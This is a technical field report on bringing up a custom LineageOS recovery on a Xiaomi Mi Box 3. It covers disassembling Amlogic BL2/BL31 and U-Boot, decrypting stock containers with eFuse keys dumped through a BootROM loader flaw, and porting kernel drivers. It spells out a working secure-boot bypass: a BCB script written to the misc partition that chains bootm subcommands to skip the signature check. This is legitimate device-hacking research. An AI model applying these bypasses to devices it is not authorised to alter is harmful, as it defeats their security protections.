The Amlogic GXL maskrom (`1b8e:c003`, reached through the short-pad testpoints) was reachable, but the BootROM USB download protocol was password-locked: `update identify` printed `Need Password... Password check NG`, `update chipid` returned ASCII `BAD PASSWORD`, and `readReg` returned `BAD ` for every address (the `update` tool is from `radxa/aml-flash-tool`). Both `aml_autoscript` and U-Boot burn mode (`usb_burning`) were dead ends. A 16-byte generic Mi Box password then unlocked the maskrom (`Password check OK`). The `optimus` secure-download protocol was driven through `superna9999/pyamlboot`, following the approach of `mrnguyen211190/mibox_firmware_unbrick`: split the stock bootloader in DDR/UBOOT parts to reach U-Boot TPL burning mode (`identify 0-7-0-16`). The same BootROM unsigned-code-loader flaw, published by Frederic (`frederic/amlogic-usbdl`) and extended to S905/S905X/S905W by Raxone (`Raxone/amlogic-usbdl_s905_s905x_s905w`), was later used for the read-only eFuse dump that decrypted the stock recovery (section 16.3). The eMMC itself was healthy; `store init`, `amlmmc rescan` and `amlmmc list` worked, even though the male-male USB bulk transfers were marginal and needed reset/retry loops.

With the correct Android 9 PI/3934 OTA extracted outside the box (the `system.new.dat.br` converted with brotli and a small `sdat2img.py`), the box's own burning mode was used to write the images back: `flash_a9.py` performed a per-partition download and verified each partition's SHA-1, and `finalize_a9.py` rewrote the encrypted `dtb`, the bootloader user area and both hardware boot partitions (`boot0`/`boot1`), cleared `misc`, and set `upgrade_step=4` plus `force_auto_update=false` in the environment. A cold power-cycle then showed the clean A9 secure chain on UART (`BL2` Jan 2019, `BL31`/TEE 2021, all `R1024 check pass` lines) before production U-Boot went silent again. That detour also found the UART pads (`115200 8N1`) and produced the two boot logs used throughout Part III.

## 15. What the unlock bought, and what it did not

The environment exploit gave four practical things:

- an orange/unlocked bootloader with working fastboot and partition-size introspection;
- a full stock backup and a reliable signed-OTA restore path;
- the ability to run a stock recovery from USB as a safe harbor;
- enough access to the boot environment to see how the vendor script actually boots kernels.

It did **not** disable the Amlogic secure boot chain. `fastboot getvar secure` still returned `no`, which only describes the Android AVB/fastboot state. The stock bootloader's `recovery_from_udisk` path still calls `bootm` with our unsigned image and still fails on the AMLSECU check; the `imgread kernel` path checks the same container before U-Boot parses it. The unlock made it possible to flash and test; it did not make the box boot unsigned code.

To get past that wall we had to stop treating U-Boot and the secure firmware as black boxes. The next step was to decompress the BL33 payload, disassemble BL2, BL31 and U-Boot, and read what their command parsers actually did.

---

# Part III — Reading the disassembled files to bypass secure boot

With an unlocked bootloader and a complete stock backup in hand, the next project was to boot a real LineageOS 24.0 recovery on Linux 5.15. This is a field report from that climb, not a finished installation manual: the recovery boots, the partition table matches stock, root `adb` works, and the recovery menu has been displayed on a TV, but the full installation and a few display and input fixes are still open.

The interesting part is the road: a secure-boot wall, two bugs hidden in U-Boot's command parsing, a partition table that was never written to the disk, and an HDMI PLL whose multiplier was left at half speed by an empty stub function. The first half of that work was reading the disassembled firmware.

## 16. Disassembling BL2 and BL31: the AMLSECU wall

The first surprise of the bring-up was that `fastboot getvar unlocked` returning `yes` and the boot screen turning orange did not mean the Amlogic boot chain had stopped checking signatures.

The boot chain on this box is visible on a 115200 8N1 UART, and it has several independent walls:

- **BL1** in the GXL mask ROM reads fuses and establishes the root of trust.
- **BL2** (`gxl g152d217`, built 14 Jan 2019) authenticates a bootloader container before executing it.
- **BL31 / BL32** (ATOS TEE, 2021 build, `Amlogic-secure-boot-module-v0.4`) provides a runtime secure-boot service.
- **BL33 / U-Boot** (`U-Boot 2015.01-gada51b0-dirty`, 28 Sep 2021) is the layer we can actually talk to during boot and from the shell.

Reading the disassembled blobs filled in the details the UART could only hint at. On the BL2 side, the bootloader partition starts with an AMLC segment: a 0x200-byte RSA-1024 header (four blocks) followed by an AES-CBC payload whose first 0x200 bytes are stored rotated at the tail and copied back at runtime. `verify_amlc` at offset `0x8990` checks the four RSA blocks against the OEM key, validates the header, hashes the ciphertext with SHA-256 and decrypts it; the decrypted runtime image starts at `0xd9000010` (the first 16 bytes are the AES-CBC IV). On the BL31 side, the `AMLSECU!` verifier is visible around offsets `0x1ca2c` (magic check), `0x1c90c` (RSA-1024 signature check over the header) and `0x1c17c` (per-block verification and decryption). The fused key lives in secure-world state, not anywhere in the blobs.

The Android unlock only affects Android Verified Boot and the fastboot state. The Amlogic signature checks are fused and continue to run. The production A9 U-Boot is silent on the serial port and does not accept console input; the old A8 U-Boot printed on UART, which is why some public notes about interrupting the box no longer apply to newer units.

![Boot chain and AMLSECU gate](12-secure-boot-wall.svg)

*Figure 12 — The Amlogic chain on `once`: BL2 verifies AMLC containers, BL31 verifies the kernel's AMLSECU container through SMC `0x820000ff`, and unlocking the bootloader does not disable either check.*

### 16.1 AMLSECU, the actual wall

Stock boot and recovery images on this box are Android boot images whose kernel payload at offset `0x800` starts with a container magic:

```text
41 4d 4c 53 45 43 55 21 05 09 00 00
A  M  L  S  E  C  U  !  0x0905
```

That is the `AMLSECU!` header: a 0x140-byte structure carrying the version (`0x0905`), `nBlkCnt = 3`, a timestamp and three `t_aml_enc_blk` descriptors (0x60 bytes each) with offset, raw length, signature length, alignment, total length and `SHA2KeyID` for the kernel, ramdisk and DTB blocks. Each block has its own AMLC header, SHA-256 and RSA signature data. BL31 hashes bytes `0x000..0xe00` and verifies a 512-byte RSA-1024 signature at `+0xe00` against a key hash fused into the SoC, then decrypts the blocks with AES-CBC. The private key is not on the device.

When U-Boot's ordinary `bootm` command is called, it invokes `aml_sec_boot_check(AML_D_P_IMG_DECRYPT, loadaddr, 0x1800000, 7)` through SMC `0x820000ff` before parsing the image. The BL31 module checks the container and decrypts the payload blocks before U-Boot ever sees a kernel.

Three experiments made the behaviour very concrete:

1. **A raw gzip kernel with no AMLSECU wrapper** did not even produce a signature error. BL31 failed the magic check (`0x1ca2c` checking for `AMLSECU!`) and returned `0x726 = 1830`; the box sat silently at `domain-0 init dvfs: 4`.
2. **A stock recovery image with its 512-byte RSA signature zeroed (image bytes `0xe00..0xfff`) and the encrypted content intact** produced `aml log : R~1024 check fail with ERR = 1752` on the UART and powered the box off. The signature is not merely checked for presence; it is verified against the fused key even in the unlocked orange state.
3. **The stock image with its valid signature** printed `R1024 check pass!` and booted.

For comparison, the BL2/AMLC path has a similar structure: an RSA-1024-signed header, SHA-256 over the ciphertext, and AES-CBC decryption of the bootloader payload. There is no useful signature-forgery shortcut here. We did not have the OEM private key, and nothing in this article forges one.

The only remaining options were to find a path that runs a kernel without calling `aml_sec_boot_check`, or to exploit the secure monitor itself. We did not pursue a secure-monitor exploit for booting the kernel; a BootROM unsigned-code loader was used separately only for a read-only eFuse dump (section 16.3), and the bootloader turned out to have a much simpler problem.

### 16.2 The false lead: `recovery_from_udisk`

The stock U-Boot environment has a recovery path called `recovery_from_udisk`. It loads `recovery.img` and `dtb.img` from a FAT32 USB stick into RAM, runs `aml_autoscript` if present, and then calls `bootm ${loadaddr}`. Because it does not use `imgread` — the command that reads a partition and calls the secure check on the way — it looked at first like it might bypass the check.

It does not. The check is inside `bootm` itself, not inside `imgread`. A test with a custom USB recovery image reached BL31 and failed with the same `ERR = 1830` as any other raw kernel. Worse, when the update path fell through to `recovery_from_flash`, the DTB loaded from the USB stick was still sitting at `0x1000000`, so the stock 4.9 recovery kernel booted with a 5.15 DTB and panicked in the USB driver. The first test therefore ended in a stock Android boot, not in a custom recovery.

This was the point where the task turned from "find a signing bypass" into "read the U-Boot code".

### 16.3 Opening the stock containers with the eFuse keys

The read-only eFuse dump obtained with the BootROM unsigned-code-loader (`amlogic-usbdl`, see section 14) also opened the stock A9 images. The chain is layered:

1. The 32-byte AES key in the eFuse dump (`aeskey.bin`) decrypts the bootloader partition image with AES-256-CBC and a zero IV, recovering `a9_plain` / the FIP.
2. The FIP contains the key database for the `AMLSECU!` blocks. The 1024-bit RSA key matching key ID `ef8996bd5ce1740a66a97d9654bb18f282fc3aef4beb7fbf4fc7e4bc47601492` (public exponent `0x10001`) opens each block's 0x100-byte AMLC header: because this key is RSA-1024, the header ciphertext is processed as two 0x80-byte chunks and the results concatenated, yielding the `AMLC` structure with magic at +12 and +0xfc.
3. The AMLC header carries the per-block AES-256 key and IV (`desc` field `AES-CBC2021/09/28 18:30:...`), plus `firstblk`, `encsize`, `decsize` and SHA-256 metadata. The encrypted payload is read as `encsize` bytes after the 0x200-byte header area; in encrypted form the logical stream is rotated by `headersize`: decrypt `enc[-0x200:] + enc[:-0x200]` with AES-256-CBC (no padding).
4. For the kernel block, the boot image has its first 0x800 bytes stored rotated at the end of the boot image data (`offset 0xf96800 = second_offset + second_size_stored`); BL31 moves them back to `loadaddr + 0x800` after verifying the image signature. The recovered kernel block then yields the AMLC header as above.

Result on stock recovery image `e2dbea97…`:

- `kernel.decrypted` is a gzip stream decompressing to an ARM64 `kernel.Image` whose version string is `Linux version 4.9.113-g72d7d04-dirty ... #1 SMP PREEMPT Tue Sep 28 18:17:00 CST 2021`.
- `ramdisk.decrypted` is a gzip stream decompressing to a 10 MB cpio archive, extracted to 129 files including `sbin/recovery` (1.8 MB, 32-bit ARM static stripped), `init`, `adbd`, `busybox`, `etc/recovery.fstab` and `init.recovery.amlogic.rc`.
- `second.decrypted` is 59,904 bytes: the first 59,424 bytes equal the OTA `dt.img` (itself a still-encrypted `defendkey` dtb blob starting with the `ef8996bd…` key ID, followed by 480 bytes of zero padding). It is not a raw FDT; the live FDT used for DTS work is the separate `fdt.dtb`.

The AMLC/RSA/AES container description and reference scripts came from `yangfl/s905-decrypt` (based on the Phicomm N1 S905D writeup); this port only had to split the RSA-1024 header into 0x80-byte chunks and handle the Android 9 AMLSECU wrapper. Lab artifacts and disassembly are under `~/once/disasm-stock-recovery/`.

## 17. Decompressing U-Boot and the two command-parser bugs

The BL33 payload is compressed in a custom LZ4 container (a `0x5c`-byte descriptor, a `0x24`-byte block header, then raw LZ4 blocks). Decompressing it gave an 867 KB U-Boot image for A9. That image is a classic Amlogic 2015.01 U-Boot with the vendor patches and a command parser that trusts its own input.

Two details in it changed everything.

### 17.1 `bootm` subcommands run before the signature check

The Android/Linux `bootm` command in this U-Boot has a subcommand parser. The first argument is inspected: if it is numeric, U-Boot treats it as a load address and goes through the normal `bootm` path, including the SMC call to `aml_sec_boot_check`. If it is a word, it is dispatched to `do_bootm_subcommand()` before the signature check.

The subcommands form a state machine:

```text
start    -> 0x1 | 0x2 | 0x4    load headers and locate kernel/ramdisk
loados   -> 0x8                load the OS payload
ramdisk  -> 0x10               load ramdisk if separate
fdt      -> 0x20               load/select FDT
cmdline  -> 0x40
bdt      -> 0x80
prep     -> 0x100              image_setup_linux()
fake     -> 0x200
go       -> 0x400              jump to the kernel
```

The important sequence is:

```text
bootm start 1080000
bootm loados
bootm prep
bootm go
```

Those calls run the same image parsing, gunzipping and Linux hand-off as a normal `bootm`, but the first argument is the string `start` rather than the numeric address, so the vendor SMC check is never invoked. The kernel jumps to EL2 and boots.

### 17.2 `bcb uboot-command` gives us a script at preboot

Having a bootm bypass is only useful if we can execute it. The stock U-Boot environment already contains a command in `preboot`:

```text
preboot=run cmdline_keys;run bcb_cmd; run factory_reset_poweroff_protect;
        run upgrade_check; run init_display; run storeargs;
        bcb uboot-command;run switch_bootmode;
```

`bcb` is an Android bootloader-message command. In this U-Boot (`do_bcb` around offset `0x13e00`) it reads `0x440` = 1088 bytes from the `misc` partition and interprets them as:

```text
offset 0x00   command[32]    mark matched against "boot-recovery" / argv[1]
offset 0x20   status[32]     free-form status
offset 0x40   recovery[768]  NUL-terminated U-Boot command script
```

When `preboot` runs `bcb uboot-command`, the `command` field is compared to the prefix `uboot-command`, and the string in `recovery[768]` is passed to `run_command()`.

There is a useful side effect in `do_bcb`: if the script returns to U-Boot, the first `0x340` bytes of `misc` are cleared and written back. If the script ends by jumping into a kernel with `bootm go`, U-Boot never returns, so the BCB remains in `misc` and fires again on the next power cycle. That gives a persistent, software-only boot hook with no change to `bootloader`, `env`, or any signed partition.

The payload we wrote is 1088 bytes:

```text
command  = "uboot-command"
status   = "N/A"
recovery = "usb start 0; if fatload usb 0 1080000 recovery.img; then
            if fatload usb 0 0x1000000 dtb.img; then
            if bootm start 1080000; then if bootm loados; then
            if bootm prep; then bootm go; fi; fi; fi; fi; fi"
```

It is deliberately nested and conditional. If the USB stick is absent, the first `fatload` fails, the script falls through and returns, `do_bcb` clears the BCB, and the box proceeds to boot stock Android. If the USB stick is present, the two `fatload`s put our recovery image at `0x1080000` and our DTB at `0x1000000`, and the `bootm` subcommand chain starts the custom 5.15 kernel. Because the SMC check is only in the numeric `bootm` path, the unsigned image boots.

![BCB and bootm bypass](13-bcb-bootm-bypass.svg)

*Figure 13 — The two U-Boot quirks that combine into a boot hook: a `misc` BCB script executed from `preboot`, and the non-numeric `bootm` subcommand path that skips `aml_sec_boot_check`.*

### 17.3 A tool to manage the payload

Writing raw `misc` bytes from a shell got old quickly, so the payload is now managed by `mibox-bcb`. It always talks to the explicit ADB serial `13878580326574`, verifies the product and serial, arms the RAM-only root helper if needed, saves a backup of the 1088-byte `misc` area to `~/once/bcb-backups/`, writes the payload, reads it back, and restores the backup if the readback does not match. It never reboots the box by itself.

```sh
# Default: recovery.img + dtb.img from the USB stick, no reboot
mibox-bcb

# Print the script and hash without touching the box
mibox-bcb build
mibox-bcb --dry-run

# Variants
mibox-bcb --recovery recovery-v2.img --dtb dtb.img
mibox-bcb --no-dtb
mibox-bcb --cmd 'usb start 0; bootm start 1080000; ...'

# Inspect / clear / restore
mibox-bcb show
mibox-bcb clear
mibox-bcb restore ~/once/bcb-backups/misc-before-20261216T010701Z.bin
```

The default payload is 1088 bytes and has SHA-256 `49d45f8df62804a3d93eed68656bf7b1a9530c37513570872a79f5fc42c1f95e`.

The first time this ran in anger, the interesting mistake was not in the payload but in the reboot trigger. A delayed background `sleep 120; /system/bin/reboot` from the root helper never fired; a manual power-cycle worked. The lesson is simple: the BCB stays armed across a shutdown as long as the box does not boot, so there is no reason to race a timer. Write the BCB, swap the single USB cable from the PC to the USB stick, and power-cycle.

## 18. First light on 5.15, then two kernel bugs

The first boot with the BCB hook produced a real Linux 5.15 boot log on UART4:

```text
Linux version 5.15.226-android14-11-g3ea20546d470
Machine model: Xiaomi Mi Box 3
...
Freeing initrd memory: 9232K
```

The recovery ramdisk unpacked, initcalls ran, and then the kernel died at 4.9 seconds. Two bugs had to be cleared before recovery could reach userspace.

### 18.1 The NULL compatible string in `osd_probe()`

The first panic was a clean NULL dereference:

```text
Unable to handle kernel read from unreadable memory at virtual address 0000000000000000
pc : __pi_strcmp+0xb8/0xf0
lr : osd_probe+0x4a8/0xcb0
...
Call trace:
 __pi_strcmp+0xb8/0xf0
 platform_probe+0xa8/0xd0
 really_probe+0xc4/0x304
 ...
```

The OSD framebuffer driver looks up its `memory-region` phandle, then reads the `compatible` property of that reserved-memory node and calls `strcmp(compatible, "shared-dma-pool")` without checking whether the property exists. Our bring-up device tree had pinned the U-Boot logo surface in `/reserved-memory/linux,meson-fb` with a `reg` and `no-map`, but no `compatible` property. The property lookup returned `NULL`, and `strcmp` read address zero.

Two fixes landed:

- the DTB node gained `compatible = "shared-dma-pool"` (without `reusable`, so it still takes the reserved-memory branch rather than the CMA branch);
- the kernel driver gained a NULL guard, making `compatible && !strcmp(compatible, ...)`.

With those, the OSD probe succeeded and the box reached the recovery userspace: init first and second stage, SELinux policy loading, `systemcontrol`, the recovery service, and fastboot/adb services all started.

### 18.2 The 60-second no-map panic

The next panic waited almost exactly 65 seconds after boot:

```text
[   64.627789] aml_media: free_reserved_mem 4596 logo start_addr=3d800000, end=3e000000
[   64.634865] Unable to handle kernel paging request at virtual address ffffff803d800000
...
Workqueue: events mem_free_work
pc : __memset+0x16c/0x188
lr : aml_free_reserved_area+0x78/0x124
...
 mem_free_work+0xb8/0xf8
```

`osd_probe()` schedules `mem_free_work()` after 60 seconds to reclaim the logo portion of the framebuffer. When the reserved-memory node is not a CMA pool (`is_cma == false`), `free_reserved_mem()` calls `aml_free_reserved_area(__va(start), __va(end), ...)`, which zeroes the pages through the kernel's linear map.

But our `linux,meson-fb` region is `no-map`: it was deliberately removed from the linear map so the kernel would not reuse the U-Boot logo surface. `__va(0x3d800000)` is therefore an unmapped virtual address, and the memset takes an unhandled translation fault in a workqueue. The fix in commit `704af3b83` checks `memblock_is_map_memory(start)` and skips the reclaim for a `no-map` region:

```text
aml_media: free_reserved_mem: fb reserved area 3d800000 is no-map, skip reclaim
```

No panic after that. Recovery could stay alive indefinitely.

There was also an earlier USB-related panic during bring-up, fixed in commit `c059c0ce2`: the legacy `dwc_otg` driver called `devm_clk_get()` for three USB clocks and passed the result directly to `clk_prepare_enable()` without an `IS_ERR()` check. When the controller probed before the clock controller, the returned `ERR_PTR(-EPROBE_DEFER)` was dereferenced and panicked with `exitcode=0x0b`. Once the driver propagated `-EPROBE_DEFER` instead of hardcoding `-ENODEV`, the USB device controller deferred its probe and came back up, which is why `adb` over the USB port works in recovery now.

## 19. Twenty partitions that were never written

With the kernel staying up, the next problem was more embarrassing: recovery could not find `/dev/block/misc`, `/dev/block/cache`, or any other partition, and `init` timed out waiting for partitions.

The kernel log from `mmc_dtb.c` was direct:

```text
[mmc]: magic error:
[mmc]: [mmc_read_partition_tbl]: partition verified error
[mmc]: [mmc_read_partition_tbl] mmc read partition ERROR!
```

This driver is compiled with `CONFIG_AMLOGIC_DTS_PARTITION=y`. Despite the name, in this 5.15 tree it only knows how to read a stored Amlogic partition table (`MPT`) from eMMC at:

```text
MMC_BOOT_PARTITION_SIZE     = 4 MiB   (0x00400000)
MMC_BOOT_PARTITION_RESERVED = 32 MiB  (0x02000000)
offset                       = 36 MiB  (0x02400000, LBA 73728)
```

The table format is a 24-byte header plus 32 entries of 40 bytes, magic `"MPT"`, with a `part_num` and a u32 checksum over the entries. On this box the bytes at 36 MiB were all zero, which is why the printed magic string was empty.

We checked the obvious alternatives before blaming the driver:

- LBA 1 did not contain `EFI PART`; the beginning of the eMMC is the encrypted bootloader, not a GPT.
- The first 64 MiB of `mmcblk0` contained no `MPT` string at all, and neither did `mmcblk0boot0`.
- The stock 4.9 kernel nevertheless created 20 partitions: `bootloader`, `reserved`, `cache`, `env`, `logo`, `recovery`, `tee`, `dtbo`, `cri_data`, `misc`, `param`, `boot`, `rsv`, `vendor`, `odm`, `metadata`, `vbmeta`, `system`, `product`, `data`.

The answer was in the live device tree. The stock FDT contains a `/partitions` node. The stock 4.9 driver read that node; the 5.15 driver had lost that path. The 2019 U-Boot on `once` never wrote an MPT to eMMC in the first place — it passed the partition list to Linux in the device tree it booted with.

### 19.1 17 in the tree, 20 on the disk

There was a subtlety. Dumping the live stock `/partitions` node showed `parts = <17>` with entries for logo, recovery, tee, dtbo, cri_data, misc, param, boot, rsv, vendor, odm, metadata, vbmeta, system, product, cache and data. The stock boot log and `/proc/partitions` showed 20 block devices: the three fixed-zone partitions `bootloader`, `reserved` and `env` were also present, and `cache` sat early in the physical order rather than where it appeared in the live node.

Because the partition offsets are simply contiguous from offset zero, the order and sizes are not cosmetic. A single misplaced entry would make `system` or `data` point at the wrong sectors. We therefore took the full 20-entry order and sizes from the stock 4.9 boot log and rewrote `partition_mbox_once.dtsi` accordingly (commit `14f41acdb`), adding the three missing fixed-zone partitions and fixing the earlier order mistakes.

On the driver side, commit `a3fa23884` adds a fallback in `mmc_dtb.c`. When `mmc_read_partition_tbl()` fails, `get_partition_from_dts()`:

1. finds `/partitions`;
2. reads the `parts` count;
3. walks `part-0` … `part-(parts-1)` phandles, reading `pname`, `size` and `mask` from each node;
4. lays them out contiguously from offset 0;
5. fills the same `mmc_partitions_fmt` structure the MPT path uses and calls the existing `add_emmc_partition()`.

The `data` partition uses the all-ones size marker and is filled to the end of the device.

The result in the next boot log was exactly the stock layout:

```text
[mmc]: [mmc_read_partition_tbl]: partition verified error
[mmc]: get_partition_from_dts: built 20 partitions from DTS /partitions
[mmc]: [mmcblk0p01]           bootloader  offset 0x000000000000, size 0x000000400000
[mmc]: [mmcblk0p02]             reserved  offset 0x000000400000, size 0x000000800000
[mmc]: [mmcblk0p03]                cache  offset 0x000000c00000, size 0x000010000000
[mmc]: [mmcblk0p04]                  env  offset 0x000010c00000, size 0x000000400000
[mmc]: [mmcblk0p05]                 logo  offset 0x000011000000, size 0x000000400000
[mmc]: [mmcblk0p06]             recovery  offset 0x000011400000, size 0x000001800000
...
[mmc]: [mmcblk0p20]                 data  offset 0x000079c00000, size 0x000158400000
```

![Partition table from the device tree](14-partition-dt.svg)

*Figure 14 — No stored MPT or GPT exists on the eMMC; the 5.15 amlmmc driver now falls back to the live DT `/partitions` node and lays the 20 entries out contiguously from offset 0, byte-for-byte matching the stock 4.9 table.*

With `/dev/block/misc` and the rest of the block devices present, recovery finally mounted `cache` and `data`, cleared the BCB, and started `adbd`. There is something pleasantly recursive about using `adb` from the custom recovery that was booted by the BCB: the USB port that only had a stick in it for U-Boot can now be used for a shell once the kernel is up.

## 20. The display: half the pixel clock and the wrong framebuffer

The recovery was running, but the TV showed a message instead of a menu:

```text
Signal out of range — H = 34.2 kHz, V = 30 Hz
Switch to 1920 x 1080 60 Hz — sleeping in 28 seconds
```

1080p60 has a horizontal frequency around 67.5 kHz and a vertical rate of 60 Hz. The box was outputting 33.75 kHz / 30 Hz — almost exactly half speed. The same division by two appeared at lower modes: 720p came out around 23 kHz.

This was not an EDID or mode-setting mistake. The kernel picked the right VIC (1080p60), the ENCP timing registers had the correct totals (`Htotal = 2200`, `Vtotal = 1125`), and the HDMI transmitter format parameters were right. The pixel clock feeding the ENCP was 74.25 MHz instead of 148.5 MHz.

### 20.1 An empty stub left the bootloader's PLL multiplier

The GXL HDMI PLL path lives in `drivers/media/vout/hdmitx20/hw/hw_gxl.c`. The function that programs the PLL for the pixel clock is `set_gxl_hpll_clk_out()`. In this 5.15 tree it had been merged as:

```c
void set_gxl_hpll_clk_out(unsigned int frac_rate, unsigned int clk)
{
    /* TODO */
}
```

An empty stub. The PLL register therefore kept the value the bootloader had left: multiplier `M = 123`, `N = 1`, about a 2.97 GHz DCO instead of the 5.94 GHz needed for 148.5 MHz. Every rate was half of what the rest of the pipeline expected.

The fix in commit `5f059ad22` programs `M = 0xf7` (247) for the 5.94 GHz case. The GXL PLL has no ×2 pre-multiplier like GXBB, so 247 is the direct value; the bootloader's `N`, fractional term and analog loop registers already lock this configuration. The function writes the multiplier bits, pulses the reset bit, and waits for the lock bit:

```c
case 5940000:
    hd_set_reg_bits(P_HHI_HDMI_PLL_CNTL, 0xf7, 0, 9); /* M = 247 */
    hd_set_reg_bits(P_HHI_HDMI_PLL_CNTL, 1, 28, 1);   /* reset */
    usleep_range(10, 20);
    hd_set_reg_bits(P_HHI_HDMI_PLL_CNTL, 0, 28, 1);   /* release */
    while (cnt-- &&
           !(hd_read_reg(P_HHI_HDMI_PLL_CNTL) & (1 << 31)))
        usleep_range(50, 60);
    HDMITX_INFO("gxl hpll 5.94G: cntl=0x%x\n",
                hd_read_reg(P_HHI_HDMI_PLL_CNTL));
    break;
```

There was a second detail: recovery inherits the display mode from U-Boot. The kernel logs `alread display in uboot` and does not re-run the PLL setup until a mode change happens. While the box is already running, a forced modeset through the display sysfs node does it:

```sh
echo "$(cat /sys/class/display/mode)" > /sys/class/display/mode
```

That produced:

```text
[hdmitx:] config HPLL = 5940000 frac_rate = 1
gxl hpll 5.94G: cntl=0xc00002f7
```

and a valid 1080p60 signal on the TV. Wiring that modeset into an early recovery service, rather than doing it by hand over adb, is one of the remaining tasks.

### 20.2 minui was drawing on the wrong fb

Fixing the pixel clock gave the TV a valid signal, but still no recovery menu. The logs showed the recovery UI running, so where was it drawing?

There are two framebuffers in play during recovery:

- `fb0`: the simple-framebuffer created by the kernel for early boot, pointing at the U-Boot logo surface at `0x3d800000`;
- `fb1`: the real Amlogic OSD framebuffer (`OSD FB`, osd1), registered later when the media modules load and the actual OSD hardware plane is configured.

The OSD path is also what is scanned out to HDMI once the display driver takes over. minui, the recovery UI library, hardcodes `/dev/graphics/fb0`. It was drawing the menu into the simplefb surface that was no longer the scanned plane.

The workaround was to point fb0 at fb1 and restart the recovery service:

```sh
rm -f /dev/graphics/fb0
ln -s /dev/graphics/fb1 /dev/graphics/fb0
setprop ctl.restart recovery
```

minui reopened `/dev/graphics/fb0`, now fb1, drew on the real OSD plane, and the recovery menu appeared on the TV. The clean version — a proper service or init hook after fb1 exists — is still to be written; an `on init` script cannot wait for fb1 because the OSD device appears much later, and using `exec` from init is blocked by SELinux anyway. A small service with the right `seclabel` is the path.

![HDMI PLL and recovery framebuffer](15-hdmi-clock.svg)

*Figure 15 — Top: the stub left M=123 and produced 74.25 MHz / 30 Hz instead of 148.5 MHz / 60 Hz; M=247 restores the 5.94 GHz DCO. Bottom: minui was drawing to the simplefb `fb0` instead of the OSD `fb1` plane, fixed by remapping the device node and restarting recovery.*

### 20.3 The remote is Bluetooth, not IR

One more input surprise showed up while trying to use the menu. The Mi Box 3 remote does not emit IR events on this unit; it pairs over Bluetooth. The recovery kernel's input devices (`cec_input`, `ir_keypad_common`, `ir_keypad0_*`) never see a keypress from it. The stock recovery image had the Broadcom Bluetooth stack and the remote bonding data to bring the remote up. Our recovery does not yet include that stack.

Until the Bluetooth recovery pieces are ported, a USB keyboard works (it is not in minui's input blacklist), and of course `adb shell sendevent` is available once the UI is visible. This is a separate bring-up task, not a blocker for the kernel and partition work.

## 21. The loop, the backups, and what comes next

Once the custom recovery can boot from a BCB and talk over `adb`, the bottleneck becomes mechanical: the Mi Box 3 has one USB-A port. U-Boot needs it for the FAT32 USB stick during boot; the running recovery needs it for the `adb` cable. Every test therefore involved editing a file on the PC, unplugging, plugging the stick, power-cycling, then swapping back to the cable for a shell.

There are two ways to shrink that loop.

### 21.1 Back to the BCB, from recovery itself

Now that `/dev/block/misc` exists in recovery, the BCB can be rewritten from the running recovery over adb without going back to stock Android:

```sh
adb push misc-bcb.bin /tmp/
adb shell 'dd if=/tmp/misc-bcb.bin of=/dev/block/misc bs=1088 count=1'
adb reboot
```

The same `mibox-bcb` tool can do this on the host when connected to either stock Android or the custom recovery. The rule we adopted for every flash experiment is: **always re-arm the BCB before rebooting**. It is the only reliable safety net when testing a recovery or DTB that might not enumerate on USB.

### 21.2 The eMMC idea

With working partitions, the BCB does not have to load recovery from USB at all. A future `misc-bcb` payload can replace `fatload usb` with raw reads from the eMMC partitions:

```text
mmc dev 0
mmc read 0x1080000 <recovery-start-lba> <recovery-block-count>
mmc read 0x1000000 <dtb-start-lba> <dtb-block-count>
bootm start 1080000; bootm loados; bootm prep; bootm go
```

The bypass works the same way because it is the `bootm` subcommand path, not the storage source, that skips the SMC check. With recovery in `mmcblk0p6` and the DTB in a spare block or the `dtbo` partition, the adb cable can stay plugged in forever: push a new `recovery.img` to `/tmp`, `dd` it over the recovery partition, arm the BCB, reboot. No USB swap. This is planned, not yet wired into the tool; the stock recovery partition was backed up first (`recovery.img`, SHA-256 `e2dbea97…`), and the full stock dump is still the restore point.

The rescue loop from Part I also remains valid: the signed stock OTA on a FAT32 stick can be applied from stock recovery to restore the system and DTB if an experiment goes wrong.

## 22. Where the bring-up stands

This is a snapshot rather than a finished port. The current state on the test box:

| Piece | Status |
|---|---|
| Secure-boot bypass via `bcb uboot-command` + `bootm` subcommands | Works; custom 5.15 kernel boots from USB |
| 5.15 kernel boot to recovery userspace | Works |
| Custom recovery with all 20 eMMC partitions | Works; table matches stock byte-for-byte |
| `adb` root shell in recovery | Works over USB |
| OSD probe / 60-second `no-map` panic | Fixed (`704af3b83`) |
| USB OTG probe-order panic | Fixed (`c059c0ce2`) |
| HDMI pixel clock | Fixed in `5f059ad22`; forcing a modeset gives 1080p60; automatic modeset at recovery start still to wire |
| Recovery menu visible | Works after remapping fb0→fb1 and restarting recovery; automatic service still to write |
| OSD scaling (`free_scale`, `window_axis`, `blank`) | Open; fb0 is 720p while the output is 1080p |
| Bluetooth remote in recovery | Open; stock recovery had the BT stack, ours does not yet |
| Boot recovery from eMMC via BCB `mmc read` | Designed, not yet implemented/tested |
| Full LineageOS 24.0 install | Not yet; recovery is the milestone |

The commits that carry the work are on the `once-bringup` branch of `common_drivers`:

```text
5f059ad22  media: hdmitx20: gxl: program HDMI-PLL multiplier for 5.94GHz
2dac5482a  DNM: arm64: configs: once: route kernel console to serial for bringup
704af3b83  media: osd: once: guard reserved-memory fb probe and free
14f41acdb  arm64: dts: amlogic: once: correct eMMC partition table to stock layout
a3fa23884  mmc: amlmmc: once: build partition table from DT /partitions
c059c0ce2  usb: dwc_otg: Defer probe instead of crashing on clk EPROBE_DEFER
f1a302ee2  DNM: arm64: once: Add an early framebuffer console for bringup
```

The `DNM` (do-not-merge) commits are bring-up aids: the early simplefb console is useful while the display driver is still fragile, and the serial console routing makes UART logs available during early boot. They are intentionally marked so they do not get merged as-is.

## 23. Lessons from the climb

A few things generalize beyond this one TV box:

- **Unlocked is not the same as unsigned-boot disabled.** On Amlogic GXL, fastboot's `secure:no` / orange state relaxes Android verified boot. The fused BL2/BL31 checks still verify containers and kernels. The blank-signature test is a cheap way to prove whether a signature is actually checked or merely parsed.
- **Check the bootloader's own command parser.** The secure boot chain verified the image correctly. It was the vendor U-Boot that offered a non-numeric `bootm` subcommand path before the SMC call and a `preboot` hook that executed a script from the `misc` partition. Both are software-only and neither requires touching `bootloader` or `env`.
- **A partition table can live somewhere you are not looking.** The eMMC had neither an MPT nor a GPT, and the 5.15 driver only looked for an MPT. The ground truth was in the live device tree passed by U-Boot. When porting a vendor driver to a newer kernel, "the disk has no table" may really mean "the old kernel got the table from the DT".
